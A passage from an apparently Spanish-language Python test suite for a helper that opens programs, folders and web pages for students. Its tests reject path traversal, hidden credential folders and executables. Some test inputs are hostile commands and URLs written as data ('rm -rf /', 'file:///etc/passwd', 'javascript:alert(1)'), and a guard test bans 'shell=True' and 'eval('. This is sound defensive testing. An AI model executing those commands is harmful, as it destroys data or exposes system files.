        self.traduccion(self.langpack, "ca", "gnome-calculator", {"Calculator": "Calculadora del sistema (ca)"})
        # (la otra «Calculator» del sistema de pruebas se quita: solo queda esta, sin Name[es])
        for f in self.apps.glob("org.gnome.Calculator.desktop"):
            f.unlink()
        self.lanzar.reset_mock()
        r = pc.abrir_programa("calculadora del sistema", "es")
        self.assertTrue(r["ok"], r)
        self.assertEqual(self.args(), [["gio", "launch", str(e)]])
        r = pc.abrir_programa("calculadora del sistema (ca)", "es")
        self.assertTrue(r["ok"], r)
        self.assertEqual(pc.entender("abre la calculadora del sistema"),
                         {"que": "programa", "valor": "calculadora del sistema", "donde": "", "navegador": ""})

    def test_gettext_sin_fichero_o_roto_no_rompe(self):
        self.desktop("Raro", _id="raro-gt", **{"X-Ubuntu-Gettext-Domain": "no-existe"})
        self.desktop("Roto", _id="roto-gt", **{"X-Ubuntu-Gettext-Domain": "roto"})
        d = self.langpack / "es" / "LC_MESSAGES"
        d.mkdir(parents=True)
        (d / "roto.mo").write_bytes(b"esto no es un mo")
        self.assertEqual(pc.abrir_programa("raro", "es")["valor"], "Raro")
        self.assertEqual(pc.abrir_programa("roto", "es")["valor"], "Roto")

    def test_dominio_con_barras_no_sale_de_las_carpetas_de_traducciones(self):
        self.assertEqual(pc._traducir("../../etc/algo", "x", "es"), "")
        self.assertEqual(pc._traducir("", "x", "es"), "")

    def test_parecidos_en_el_idioma_del_alumno(self):
        r = pc.abrir_programa("Fitxer", "ca")
        self.assertEqual(r["estado"], "no_encontrado")
        self.assertIn("Fitxers", r["parecidos"])

    def test_leer_dirs_con_xdg_data_dirs(self):
        with mock.patch.dict(os.environ, {"XDG_DATA_DIRS": "/uno/share:/dos/share"}):
            d = pc._dirs_aplicaciones()
        usuario = os.path.join(str(self.casa), ".local", "share", "applications")
        self.assertEqual(d[0], usuario)
        self.assertEqual(d[1:3], ["/uno/share/applications", "/dos/share/applications"])
        self.assertIn(os.path.join(str(self.casa), ".local", "share", "flatpak", "exports", "share", "applications"), d)

    def test_dirs_por_defecto_y_extras(self):
        env = {k: v for k, v in os.environ.items() if k != "XDG_DATA_DIRS"}
        extras = ("/var/lib/snapd/desktop/applications", "/var/lib/flatpak/exports/share/applications")
        with mock.patch.dict(os.environ, env, clear=True), mock.patch.object(pc, "_APPS_EXTRA", extras):
            d = pc._dirs_aplicaciones()
        for esperado in ("/usr/local/share/applications", "/usr/share/applications") + extras:
            self.assertIn(esperado, d)

    def test_archivo_desktop_roto_no_rompe(self):
        (self.apps / "roto.desktop").write_bytes(b"\xff\xfe\x00[[[=\n")
        (self.apps / "vacio.desktop").write_text("", encoding="utf-8")
        self.comprobar("terminal", self.term)

    def test_sin_aplicaciones_instaladas(self):
        shutil.rmtree(self.apps)
        r = self.abre("calculadora")
        self.assertEqual(r["estado"], "no_encontrado")
        self.assertEqual(r["parecidos"], [])


# ---------------------------------------------------------------- carpetas y documentos

class Rutas(Base):
    def setUp(self):
        super().setUp()
        self.docs = self.casa / "Documentos"
        self.desc = self.casa / "Descargas"
        for d in (self.docs, self.desc):
            d.mkdir()

    def abre(self, ruta):
        self.lanzar.reset_mock()
        r = pc.abrir_ruta(ruta)
        self.forma(r)
        return r

    def vista(self, real):
        """Cómo se tiene que ENSEÑAR una ruta: «~/…» (o «prácticas/…» fuera de la carpeta personal), nunca la absoluta."""
        real = Path(real).resolve()
        for raiz, pre in ((self.casa.resolve(), "~"), (self.out.resolve(), "prácticas")):
            try:
                rel = real.relative_to(raiz)
            except ValueError:
                continue
            return pre if rel.as_posix() == "." else pre + "/" + rel.as_posix()
        self.fail(f"{real} no está en ninguna carpeta permitida")

    def bien(self, ruta, real):
        r = self.abre(ruta)
        self.assertTrue(r["ok"], (ruta, r))
        self.assertEqual(self.args(), [["xdg-open", str(Path(real).resolve())]], ruta)    # (lo que se lanza SÍ es la real)
        self.assertEqual(r["que"], "ruta")
        self.assertEqual(r["valor"], self.vista(real))
        for campo in ("valor", "texto"):                  # nunca la ruta absoluta ni el nombre de usuario del sistema
            self.assertNotIn(str(self.raiz), r[campo], ruta)
            self.assertNotIn(self.raiz.name, r[campo], ruta)
            self.assertNotIn(os.path.expanduser("~"), r[campo], ruta)
        return r

    def mal(self, ruta, estado="no_permitido"):
        r = self.abre(ruta)
        self.assertEqual(r["estado"], estado, (ruta, r))
        self.assertFalse(r["ok"])
        self.nada()
        return r

    def test_alias_con_los_nombres_corrientes(self):
        self.bien("descargas", self.desc)
        self.bien("documentos", self.docs)
        (self.casa / "Escritorio").mkdir()
        self.bien("escritorio", self.casa / "Escritorio")

    def test_alias_en_tres_idiomas(self):
        for a in ("Descargas", "descàrregues", "Downloads", "baixades", "la carpeta de descargas", "my downloads"):
            self.bien(a, self.desc)

    def test_alias_imagenes_musica_videos(self):
        for nombre, alias in (("Imágenes", "imágenes"), ("Música", "música"), ("Vídeos", "vídeos")):
            (self.casa / nombre).mkdir()
            self.bien(alias, self.casa / nombre)
        self.bien("Pictures", self.casa / "Imágenes")

    def test_alias_lee_user_dirs(self):
        (self.casa / "Baixades").mkdir()
        self.fichero(self.casa / ".config" / "user-dirs.dirs",
                     'XDG_DOWNLOAD_DIR="$HOME/Baixades"\nXDG_DOCUMENTS_DIR="$HOME/Documentos"\n')
        self.bien("descargas", self.casa / "Baixades")

    def test_alias_user_dirs_fuera_de_casa_se_rechaza(self):
        self.fichero(self.casa / ".config" / "user-dirs.dirs", f'XDG_DOWNLOAD_DIR="{self.otra}"\n')
        self.mal("descargas")

    def test_alias_practicas(self):
        self.bien("prácticas", self.out)
        self.bien("practiques", self.out)

    def test_practicas_sin_variable(self):
        env = {k: v for k, v in os.environ.items() if k != "SCRIPTS_ASIX_OUT"}
        with mock.patch.dict(os.environ, env, clear=True):
            self.mal("prácticas", "no_encontrado")

    def test_practicas_sin_variable_usa_el_valor_por_defecto_de_server_py(self):
        # server.py usa ~/practiques cuando SCRIPTS_ASIX_OUT no está en el entorno: pc.py tiene que usar lo mismo
        env = {k: v for k, v in os.environ.items() if k != "SCRIPTS_ASIX_OUT"}
        por_defecto = self.casa / "practiques"
        por_defecto.mkdir()
        f = self.fichero(por_defecto / "memoria.pdf")
        with mock.patch.dict(os.environ, env, clear=True):
            r = self.abre("prácticas")
            self.assertTrue(r["ok"], r)
            self.assertEqual(self.args(), [["xdg-open", str(por_defecto.resolve())]])
            self.assertEqual(r["valor"], "~/practiques")
            r = self.abre("prácticas/memoria.pdf")
            self.assertTrue(r["ok"], r)
            self.assertEqual(self.args(), [["xdg-open", str(f.resolve())]])
        con_variable = self.out / "x.pdf"
        self.fichero(con_variable)
        r = self.abre("prácticas/x.pdf")                             # con la variable puesta manda ella
        self.assertTrue(r["ok"], r)
        self.assertEqual(self.args(), [["xdg-open", str(con_variable.resolve())]])

    def test_carpeta_personal(self):
        r = self.bien("~", self.casa)
        self.assertEqual(r["valor"], "~")
        r = self.bien("carpeta personal", self.casa)
        self.assertIn("tu carpeta personal", r["texto"])

    def test_el_texto_y_el_valor_de_las_carpetas_conocidas_no_llevan_la_ruta_absoluta(self):
        r = self.bien("descargas", self.desc)
        self.assertEqual(r["valor"], "~/Descargas")
        self.assertIn("tu carpeta Descargas", r["texto"])
        r = self.bien("prácticas", self.out)
        self.assertEqual(r["valor"], "prácticas")
        self.assertIn("tu carpeta de prácticas", r["texto"])

    def test_documento_con_ruta_absoluta_escrita_por_el_alumno(self):
        f = self.fichero(self.docs / "notas.txt")
        r = self.bien(str(f), f)                      # (escribió la ruta absoluta: no vuelve en el texto)
        self.assertEqual(r["valor"], "~/Documentos/notas.txt")
        self.assertIn("el documento ~/Documentos/notas.txt", r["texto"])

    def test_los_errores_tampoco_llevan_la_ruta_absoluta(self):
        f = self.fichero(self.docs / "a.sh")
        r = self.mal(str(f))
        self.assertEqual(r["valor"], "~/Documentos/a.sh")
        for campo in ("valor", "texto"):
            self.assertNotIn(str(self.raiz), r[campo])
        r = self.mal(str(self.docs / "no-esta.pdf"), "no_encontrado")
        for campo in ("valor", "texto"):
            self.assertNotIn(str(self.raiz), r[campo])
            self.assertNotIn(self.raiz.name, r[campo])
        self.programas = set()
        r = self.mal("documentos", "no_disponible")
        self.assertNotIn(str(self.raiz), r["valor"] + r["texto"])
        self.programas = {"xdg-open"}
        self.lanzar.return_value = False
        r = pc.abrir_ruta("documentos")
        self.assertEqual(r["estado"], "error")
        self.assertNotIn(str(self.raiz), r["valor"] + r["texto"])

    def test_documento_dentro_de_un_alias(self):
        f = self.fichero(self.desc / "informe.pdf")
        self.bien("descargas/informe.pdf", f)
        self.bien("Descargas/informe.pdf", f)

    def test_ruta_relativa_a_la_carpeta_personal(self):
        f = self.fichero(self.docs / "notas.txt")
        self.bien("Documentos/notas.txt", f)
        self.bien("~/Documentos/notas.txt", f)
        self.bien(str(f), f)

    def test_extension_en_mayusculas(self):
        f = self.fichero(self.docs / "FOTO.PNG")
        self.bien("Documentos/FOTO.PNG", f)

    def test_extensiones_permitidas(self):
        for ext in ("pdf", "docx", "odt", "txt", "md", "png", "jpg", "mp3", "mp4", "mkv", "xlsx", "csv"):
            f = self.fichero(self.docs / f"a.{ext}")
            self.bien(f"Documentos/a.{ext}", f)

    def test_extensiones_prohibidas(self):
        for ext in ("sh", "py", "desktop", "AppImage", "run", "jar", "deb", "exe", "bat", "html", "svg", "js", "pdf.sh"):
            self.fichero(self.docs / f"a.{ext}")
            r = self.mal(f"Documentos/a.{ext}")
            self.assertIn("no lo abro", r["texto"])

    def test_sin_extension_ni_siendo_ejecutable(self):
        f = self.fichero(self.docs / "programa")
        os.chmod(f, 0o755)
        self.mal("Documentos/programa")
        self.fichero(self.docs / "README")
        self.mal("Documentos/README")

    def test_guion_ejecutable_con_nombre_de_documento_seguido_de_extension_real(self):
        f = self.fichero(self.docs / "informe.pdf.sh", "#!/bin/sh\n")
        os.chmod(f, 0o755)
        self.mal("Documentos/informe.pdf.sh")

    def test_fuera_de_la_carpeta_personal(self):
        self.fichero(self.otra / "a.txt")
        for r in ("/etc", "/etc/passwd", "/usr/bin", "/", str(self.otra), str(self.otra / "a.txt"), str(self.raiz)):
            self.mal(r)

    def test_ocultos(self):
        self.fichero(self.casa / ".ssh" / "id_demo")
        self.fichero(self.casa / ".config" / "algo.txt")
        self.fichero(self.casa / ".bashrc.txt")
        self.fichero(self.docs / ".secreto" / "a.txt")
        self.fichero(self.docs / ".oculto.pdf")
        for r in ("~/.ssh", ".ssh", ".config/algo.txt", str(self.casa / ".ssh" / "id_demo"), ".bashrc.txt",
                  "Documentos/.secreto/a.txt", "Documentos/.oculto.pdf", "~/.config", str(self.casa / ".config")):
            self.mal(r)

    def test_punto_punto(self):
        self.fichero(self.otra / "a.pdf")
        for r in ("../otra/a.pdf", "Documentos/../../otra/a.pdf", "..", "Documentos/..", str(self.docs / ".." / ".." / "otra")):
            self.mal(r)

    def test_enlace_que_apunta_fuera(self):
        self.fichero(self.otra / "a.pdf")
        os.symlink(self.otra, self.casa / "atajo")
        os.symlink(self.otra / "a.pdf", self.docs / "enlace.pdf")
        self.mal("atajo")
        self.mal("atajo/a.pdf")
        self.mal("Documentos/enlace.pdf")

    def test_enlace_a_una_carpeta_oculta(self):
        (self.casa / ".config").mkdir()
        os.symlink(self.casa / ".config", self.casa / "Ajustes")
        self.mal("Ajustes")

    def test_enlace_que_apunta_dentro_vale(self):
        f = self.fichero(self.docs / "real.pdf")
        os.symlink(f, self.desc / "atajo.pdf")
        self.bien("Descargas/atajo.pdf", f)

    def test_enlace_con_nombre_de_documento_a_un_guion(self):
        f = self.fichero(self.docs / "real.sh", "#!/bin/sh\n")
        os.symlink(f, self.docs / "bonito.pdf")
        self.mal("Documentos/bonito.pdf")

    def test_tuberia_o_cosa_rara_no_se_abre(self):
        os.mkfifo(self.docs / "tuberia.txt")
        self.mal("Documentos/tuberia.txt")

    def test_no_existe(self):
        r = self.mal("Documentos/no-esta.pdf", "no_encontrado")
        self.assertIn("No encuentro", r["texto"])

    def test_dentro_de_la_carpeta_de_practicas_aunque_este_en_una_oculta(self):
        oculta = self.casa / ".local" / "share" / "salida"
        oculta.mkdir(parents=True)
        f = self.fichero(oculta / "practica.txt")
        with mock.patch.dict(os.environ, {"SCRIPTS_ASIX_OUT": str(oculta)}):
            self.bien(str(f), f)
            self.bien("prácticas/practica.txt", f)
            self.bien("prácticas", oculta)
            self.mal("~/.local/share/salida/practica.txt")

    def test_otro_usuario_y_letras_de_control(self):
        for r in ("~otro/x.pdf", "Documentos/a\x00.pdf", "Documentos/a\n.pdf", "x" * 1500):
            self.mal(r, "no_permitido")

    def test_vacia_o_no_es_texto(self):
        for r in ("", "  ", None, 5, b"/etc"):
            self.assertEqual(pc.abrir_ruta(r)["estado"], "error")
        self.nada()

    def test_sin_carpeta_personal_valida(self):
        with mock.patch.dict(os.environ, {"HOME": "/", "SCRIPTS_ASIX_OUT": ""}):
            self.mal("Documentos")

    def test_gio_si_no_hay_xdg_open(self):
        self.programas = {"gio"}
        r = self.abre("documentos")
        self.assertTrue(r["ok"])
        self.assertEqual(self.args(), [["gio", "open", str(self.docs.resolve())]])

    def test_sin_xdg_open_ni_gio(self):
        self.programas = set()
        self.mal("documentos", "no_disponible")

    def test_si_no_arranca_es_error(self):
        self.lanzar.return_value = False
        r = pc.abrir_ruta("documentos")
        self.assertEqual(r["estado"], "error")

    def test_el_texto_es_honrado(self):
        f = self.fichero(self.docs / "a.pdf")
        r = self.bien("Documentos/a.pdf", f)
        self.assertIn("He pedido a tu ordenador que abra el documento", r["texto"])
        self.assertIn("no puedo ver tu pantalla", r["texto"])
        r = self.bien("documentos", self.docs)
        self.assertIn("tu carpeta Documentos", r["texto"])
        (self.docs / "curso").mkdir()
        r = self.bien("Documentos/curso", self.docs / "curso")
        self.assertIn("la carpeta ~/Documentos/curso", r["texto"])


# ---------------------------------------------------------------- otro sistema operativo

class OtroSistema(Base):
    def setUp(self):
        super().setUp()
        pc._sistema.return_value = "win32"

    def test_paginas_con_webbrowser(self):
        r = pc.abrir_web("example.com")
        self.forma(r)
        self.assertTrue(r["ok"])
        self.assertEqual(self.args(), [[pc._WEBBROWSER, "https://example.com"]])

    def test_busquedas_con_webbrowser(self):
        r = pc.buscar_web("gatos", "youtube")
        self.assertTrue(r["ok"])
        self.assertEqual(self.args(), [[pc._WEBBROWSER, "https://www.youtube.com/results?search_query=gatos"]])

    def test_navegador_concreto_no_disponible(self):
        r = pc.abrir_web("example.com", "chrome")
        self.assertEqual(r["estado"], "no_disponible")
        self.nada()
        self.assertEqual(pc.navegadores(), [])

    def test_programas_no_disponible(self):
        for s in ("darwin", "win32", "freebsd13"):
            pc._sistema.return_value = s
            r = pc.abrir_programa("calculadora")
            self.forma(r)
            self.assertEqual(r["estado"], "no_disponible")
            self.assertIn("No he abierto nada", r["texto"])
        self.nada()

    def test_rutas_no_disponible(self):
        r = pc.abrir_ruta("documentos")
        self.forma(r)
        self.assertEqual(r["estado"], "no_disponible")
        self.nada()

    def test_hacer_en_otro_sistema(self):
        self.assertEqual(pc.hacer({"que": "programa", "valor": "calculadora"})["estado"], "no_disponible")
        self.assertEqual(pc.hacer({"que": "ruta", "valor": "descargas"})["estado"], "no_disponible")
        self.assertTrue(pc.hacer({"que": "web", "valor": "example.com"})["ok"])


# ---------------------------------------------------------------- _lanzar y guardias

class Lanzar(unittest.TestCase):
    def test_lista_de_argumentos_sin_consola(self):
        with mock.patch.object(pc.subprocess, "Popen") as popen:
            self.assertTrue(LANZAR_REAL(["xdg-open", "https://example.com/a b;c"]))
        args, kw = popen.call_args
        self.assertEqual(args[0], ["xdg-open", "https://example.com/a b;c"])
        self.assertFalse(kw.get("shell"))
        self.assertTrue(kw.get("start_new_session"))
        for canal in ("stdin", "stdout", "stderr"):
            self.assertIs(kw.get(canal), pc.subprocess.DEVNULL)

    def test_lo_que_se_abre_no_hereda_las_variables_de_qt_de_la_app(self):
        sucio = {"QT_QPA_PLATFORM_PLUGIN_PATH": "/x/site-packages/cv2/qt/plugins", "QT_QPA_FONTDIR": "/x/cv2/qt/fonts",
                 "LD_LIBRARY_PATH": "/x/site-packages/cv2/../../lib64:/opt/mia/lib", "LANG": "ca_ES.UTF-8"}
        with mock.patch.dict(os.environ, sucio), mock.patch.object(pc.subprocess, "Popen") as popen:
            self.assertTrue(LANZAR_REAL(["programa"]))
        env = popen.call_args.kwargs["env"]
        self.assertNotIn("QT_QPA_PLATFORM_PLUGIN_PATH", env)
        self.assertNotIn("QT_QPA_FONTDIR", env)
        self.assertEqual(env["LD_LIBRARY_PATH"], "/opt/mia/lib")
        self.assertEqual(env["LANG"], "ca_ES.UTF-8")      # lo demás se queda

    def test_no_espera_al_programa(self):
        with mock.patch.object(pc.subprocess, "Popen") as popen:
            popen.return_value.wait.side_effect = lambda *a, **k: time.sleep(10)
            t0 = time.monotonic()
            self.assertTrue(LANZAR_REAL(["programa"]))
            self.assertLess(time.monotonic() - t0, 5)

    def test_si_no_arranca_devuelve_false(self):
        for exc in (FileNotFoundError("x"), PermissionError("x"), ValueError("x")):
            with mock.patch.object(pc.subprocess, "Popen", side_effect=exc):
                self.assertFalse(LANZAR_REAL(["programa"]))

    def test_lista_vacia(self):
        with mock.patch.object(pc.subprocess, "Popen") as popen:
            self.assertFalse(LANZAR_REAL([]))
        popen.assert_not_called()

    def test_marca_webbrowser(self):
        with mock.patch.object(pc.webbrowser, "open", return_value=True) as ab, mock.patch.object(pc.subprocess, "Popen") as popen:
            self.assertTrue(LANZAR_REAL([pc._WEBBROWSER, "https://example.com"]))
            ab.assert_called_once_with("https://example.com")
            popen.assert_not_called()
        with mock.patch.object(pc.webbrowser, "open", return_value=False):
            self.assertFalse(LANZAR_REAL([pc._WEBBROWSER, "https://example.com"]))
        with mock.patch.object(pc.webbrowser, "open", side_effect=pc.webbrowser.Error("x")):
            self.assertFalse(LANZAR_REAL([pc._WEBBROWSER, "https://example.com"]))


class Guardias(unittest.TestCase):
    FUENTE = Path(pc.__file__).read_text(encoding="utf-8")

    def test_no_hay_consola_ni_evaluacion_de_texto(self):
        prohibidas = ("shell" + "=True", "os." + "system", "os." + "popen", "ev" + "al(", "ex" + "ec(")
        for p in prohibidas:
            self.assertNotIn(p, self.FUENTE, f"pc.py no puede contener {p}")

    def test_solo_lanzar_arranca_cosas(self):
        arbol = ast.parse(self.FUENTE)
        encontrados = []

        class V(ast.NodeVisitor):
            def __init__(self):
                self.pila = []

            def visit_FunctionDef(self, n):
                self.pila.append(n.name)
                self.generic_visit(n)
                self.pila.pop()

            def visit_Call(self, n):
                nombre = ast.unparse(n.func)
                if nombre.startswith(("subprocess.", "webbrowser.", "os.exec", "os.spawn", "os.startfile")):
                    encontrados.append((nombre, self.pila[-1] if self.pila else ""))
                self.generic_visit(n)

        V().visit(arbol)
        self.assertTrue(encontrados)
        for nombre, donde in encontrados:
            self.assertEqual(donde, "_lanzar", f"{nombre} fuera de _lanzar")

    def test_solo_biblioteca_estandar(self):
        importados = set()
        for n in ast.walk(ast.parse(self.FUENTE)):
            if isinstance(n, ast.Import):
                importados |= {a.name.split(".")[0] for a in n.names}
            elif isinstance(n, ast.ImportFrom) and n.module:
                importados.add(n.module.split(".")[0])
        self.assertTrue(importados <= set(sys.stdlib_module_names), importados)

    def test_las_pruebas_no_lanzan_de_verdad(self):
        # (esta clase no tiene la sustitución de _lanzar: aquí se comprueba que el módulo la tiene nombrada así)
        self.assertTrue(callable(pc._lanzar))


# ---------------------------------------------------------------- entender

POSITIVAS = [
    # castellano
    ("abre Chrome y busca las noticias de hoy", ("buscar", "", "noticias", "chrome")),
    ("Abre Chrome y busca las noticias de hoy.", ("buscar", "", "noticias", "chrome")),
    ("ábreme el navegador y busca las noticias de hoy", ("buscar", "", "noticias", "")),
    ("abre Firefox y busca recetas de pasta", ("buscar", "recetas de pasta", "google", "firefox")),
    ("abre chromium, busca el tiempo en Girona", ("buscar", "el tiempo en Girona", "google", "chromium")),
    ("ábreme el navegador", ("web", "https://www.google.com", "", "")),
    ("abre el navegador web", ("web", "https://www.google.com", "", "")),
    ("abre Firefox", ("web", "https://www.google.com", "", "firefox")),
    ("abre Google Chrome", ("web", "https://www.google.com", "", "chrome")),
    ("abre el Edge por favor", ("web", "https://www.google.com", "", "edge")),
    ("busca recetas de pasta en YouTube", ("buscar", "recetas de pasta", "youtube", "")),
    ("busca en youtube recetas de pasta", ("buscar", "recetas de pasta", "youtube", "")),
    ("busca imágenes de gatos en google", ("buscar", "gatos", "imagenes", "")),
    ("busca pizzerías en Google Maps", ("buscar", "pizzerías", "mapas", "")),
    ("busca Linux en Wikipedia", ("buscar", "Linux", "wikipedia", "")),
    ("busca las noticias de Girona en google news", ("buscar", "Girona", "noticias", "")),
    ("busca las noticias de hoy en Chrome", ("buscar", "", "noticias", "chrome")),
    ("busca noticias deportivas en google", ("buscar", "noticias deportivas", "google", "")),
    ("busca noticias de deportes en google", ("buscar", "deportes", "noticias", "")),
    ("busca recetas de pasta desde el Chrome", ("buscar", "recetas de pasta", "google", "chrome")),
    ("busca gatos en youtube con firefox", ("buscar", "gatos", "youtube", "firefox")),
    ("en Chrome busca las noticias", ("buscar", "", "noticias", "chrome")),
    ("busca recetas de pasta en el navegador", ("buscar", "recetas de pasta", "google", "")),
    ("abre youtube.com", ("web", "https://youtube.com", "", "")),
    ("abre youtube", ("web", "https://www.youtube.com", "", "")),
    ("abre la página example.com/inicio en firefox", ("web", "https://example.com/inicio", "", "firefox")),
    ("abre la calculadora", ("programa", "calculadora", "", "")),
    ("abre un terminal", ("programa", "terminal", "", "")),
    ("abre el explorador de archivos", ("programa", "explorador de archivos", "", "")),
    ("abre Packet Tracer", ("programa", "Packet Tracer", "", "")),
    ("abre VirtualBox", ("programa", "VirtualBox", "", "")),
    ("abre el monitor del sistema", ("programa", "monitor del sistema", "", "")),
    ("abre Writer", ("programa", "Writer", "", "")),
    ("abre VS Code", ("programa", "VS Code", "", "")),
    ("abre la carpeta de descargas", ("ruta", "descargas", "", "")),
    ("abre mis documentos", ("ruta", "documentos", "", "")),
    ("abre la carpeta de prácticas", ("ruta", "prácticas", "", "")),
    ("abre el documento informe.pdf", ("ruta", "informe.pdf", "", "")),
    ("abre notas.txt", ("ruta", "notas.txt", "", "")),
    ("abre ~/Documentos/notas.txt", ("ruta", "~/Documentos/notas.txt", "", "")),
    ("por favor, abre la calculadora", ("programa", "calculadora", "", "")),
    ("hola, ábreme Firefox", ("web", "https://www.google.com", "", "firefox")),
    ("puedes abrir Firefox?", ("web", "https://www.google.com", "", "firefox")),
    ("¿Puedes abrirme la calculadora?", ("programa", "calculadora", "", "")),
    ("quiero abrir el terminal", ("programa", "terminal", "", "")),
    ("quiero que me abras Chrome", ("web", "https://www.google.com", "", "chrome")),
    # catalán
    ("obre el Firefox i cerca el temps a Girona", ("buscar", "el temps a Girona", "google", "firefox")),
    ("obre el navegador", ("web", "https://www.google.com", "", "")),
    ("obre Chrome i cerca les notícies d'avui", ("buscar", "", "noticias", "chrome")),
    ("cerca receptes de pizza a YouTube", ("buscar", "receptes de pizza", "youtube", "")),
    ("cerca imatges de gats a Google", ("buscar", "gats", "imagenes", "")),
    ("obre la calculadora", ("programa", "calculadora", "", "")),
    ("obre l'explorador de fitxers", ("programa", "explorador de fitxers", "", "")),
    ("obre la carpeta Descàrregues", ("ruta", "descargas", "", "")),
    ("abre la carpeta de descargas del curso", ("ruta", "descargas del curso", "", "")),
    ("obre els meus documents", ("ruta", "documentos", "", "")),
    ("obre youtube.com", ("web", "https://youtube.com", "", "")),
    ("si us plau, obre el Firefox", ("web", "https://www.google.com", "", "firefox")),
    ("pots obrir el terminal?", ("programa", "terminal", "", "")),
    # inglés
    ("open the calculator", ("programa", "calculator", "", "")),
    ("open a terminal", ("programa", "terminal", "", "")),
    ("open Chrome and search for cats on YouTube", ("buscar", "cats", "youtube", "chrome")),
    ("open Firefox and search the latest news", ("buscar", "", "noticias", "firefox")),
    ("search the latest news in Firefox", ("buscar", "", "noticias", "firefox")),
    ("search for linux commands on wikipedia", ("buscar", "linux commands", "wikipedia", "")),
    ("open the browser", ("web", "https://www.google.com", "", "")),
    ("open my downloads folder", ("ruta", "descargas", "", "")),
    ("open the documents folder", ("ruta", "documentos", "", "")),
    ("open example.com in chrome", ("web", "https://example.com", "", "chrome")),
    ("please open the text editor", ("programa", "text editor", "", "")),
    ("can you open Firefox?", ("web", "https://www.google.com", "", "firefox")),
    ("I want to open the settings", ("programa", "settings", "", "")),
]

NEGATIVAS = [
    "", "   ", "hola", "gracias", "abre", "busca", "abre algo", "abre zxqvk", "abre el puerto 22", "abre la carpeta",
    # preguntas
    "¿qué es Chrome?", "qué es Chrome", "what is Firefox", "what is a browser?", "cómo abro Chrome", "how do I open the calculator",
    "¿Para qué sirve el terminal?", "¿cuál es el mejor navegador?", "qui és el Firefox", "per què no s'obre Chrome",
    # búsquedas sin navegador ni sitio: las contesta el chat
    "busca en internet qué es SSH", "busca recetas de pasta", "busca qué es un servidor DNS", "search what is DNS",
    "cerca què és SSH", "search for linux commands", "busca en google", "busca en la web qué es un puerto",
    # máquinas virtuales
    "abre un terminal en la máquina Kali", "obre Firefox a la màquina virtual", "open the browser in the VM",
    "abre el navegador del servidor", "abre el cliente Windows", "busca en la máquina Ubuntu el archivo", "abre Chrome en Windows",
    "abre la calculadora en el cliente", "open a terminal on the kali machine", "abre el terminal de la MV",
    # varias cosas a la vez, negaciones y órdenes de consola
    "abre Chrome y escribe ls", "abre el terminal y borra todo", "no abras Chrome", "no abre el navegador", "nunca abras la calculadora",
    "abre Chrome. Luego cierra todo", "ejecuta rm -rf /", "borra mis documentos", "instala Chrome",
    # direcciones y cosas raras
    "abre javascript:alert(1)", "abre file:///etc/passwd", "abre data:text/html,hola", "abre chrome://settings",
    "abre example.com\nborra todo", "x" * 300,
    # no son frases
    None, 5, ["abre Chrome"],
    # R2-3: nombres de archivo y de consola de una máquina virtual, no páginas web
    "abre services.msc", "abre gpedit.msc", "obre sysdm.cpl", "abre ncpa.cpl", "abre nginx.conf", "abre resolv.conf",
    "abre named.conf", "abre index.html", "abre info.php", "abre netplan.yaml", 'obre "lusrmgr.msc"', "abre Services.MSC",
    "abre la página index.htm", "abre config.json", "abre script.ps1", "abre backup.sql",
    "abre ssh.service", "abre notas.log", "abre clave.pem", "abre cert.crt",
    # R1-7: detrás de lo que se abre o se busca hay un segundo pedido
    "busca en google cómo configurar samba y explícamelo", "busca en google cómo configurar samba y explica los pasos",
    "busca en youtube recetas de pasta y dime cuál es la mejor", "busca en google qué es DHCP y cuéntame lo que encuentres",
    "busca en google qué es DHCP y resume el primer resultado", "busca en google cómo se hace y hazlo",
    "cerca a google configurar samba i explica'm els passos", "cerca a google samba i explica", "cerca a google samba i digues què trobes",
    "search on google how to set up samba and tell me the steps", "search on google samba and explain it",
    "abre youtube.com y explícamelo", "abre Chrome y explícame qué es", "abre example.com y dime qué hay",
    "busca en wikipedia Linux y resúmelo", "busca en google samba y luego explícamelo", "busca en google samba, explícamelo",
    "busca en google samba y por favor dime qué es",
]


def _prueba_positiva(frase, esperado):
    def prueba(self):
        r = pc.entender(frase)
        self.assertIsNotNone(r, frase)
        self.assertEqual(set(r), {"que", "valor", "donde", "navegador"})
        self.assertEqual((r["que"], r["valor"], r["donde"], r["navegador"]), esperado, frase)
    return prueba


def _prueba_negativa(frase):
    def prueba(self):
        self.assertIsNone(pc.entender(frase), frase)
    return prueba


class Entender(Base):
    def setUp(self):
        super().setUp()
        self.desktop("Calculator", **{"Name[es]": "Calculadora"}, _id="org.gnome.Calculator")
        self.desktop("Wireshark", _id="wireshark")

    def test_programa_instalado_que_no_esta_en_las_tablas(self):
        self.desktop("Sonido Raro", _id="sonido-raro")
        self.assertEqual(pc.entender("abre Sonido Raro"), {"que": "programa", "valor": "Sonido Raro", "donde": "", "navegador": ""})

    def test_programa_que_solo_se_conoce_por_su_nombre_traducido(self):
        self.desktop("Sound Recorder", _id="sound-recorder", **{"X-GNOME-Gettext-Domain": "gnome-sound-recorder"})
        self.traduccion(self.locale, "es", "gnome-sound-recorder", {"Sound Recorder": "Grabadora de sonido"})
        self.assertEqual(pc.entender("abre la grabadora de sonido"),
                         {"que": "programa", "valor": "grabadora de sonido", "donde": "", "navegador": ""})

    def test_programa_que_no_esta_instalado_ni_es_conocido(self):
        self.assertIsNone(pc.entender("abre Sonido Raro"))

    def test_entender_no_lanza_nada(self):
        for f, _ in POSITIVAS:
            pc.entender(f)
        self.nada()

    def test_entender_nunca_lanza_excepciones(self):
        with mock.patch.object(pc, "_entender", side_effect=RuntimeError("roto")):
            self.assertIsNone(pc.entender("abre Chrome"))

    def test_el_valor_de_una_direccion_ya_es_valido(self):
        r = pc.entender("abre example.com/x?y=1")
        self.assertEqual(r["valor"], pc.url_valida(r["valor"]))
        self.assertEqual(r["valor"], "https://example.com/x?y=1")

    def test_mayusculas_y_acentos_en_el_valor_se_conservan(self):
        r = pc.entender("Busca PIZZERÍAS Ñoño en Google Maps")
        self.assertEqual(r["valor"], "PIZZERÍAS Ñoño")


for _i, (_f, _e) in enumerate(POSITIVAS):
    setattr(Entender, f"test_positiva_{_i:02d}", _prueba_positiva(_f, _e))
for _i, _f in enumerate(NEGATIVAS):
    setattr(Entender, f"test_negativa_{_i:02d}", _prueba_negativa(_f))


# ---------------------------------------------------------------- hacer

class Hacer(Base):
    def test_web(self):
        r = pc.hacer({"que": "web", "valor": "example.com", "donde": "", "navegador": "chrome"})
        self.forma(r)
        self.assertEqual(self.args(), [["google-chrome", "https://example.com"]])

    def test_buscar(self):
        r = pc.hacer({"que": "buscar", "valor": "gatos", "donde": "youtube", "navegador": ""})
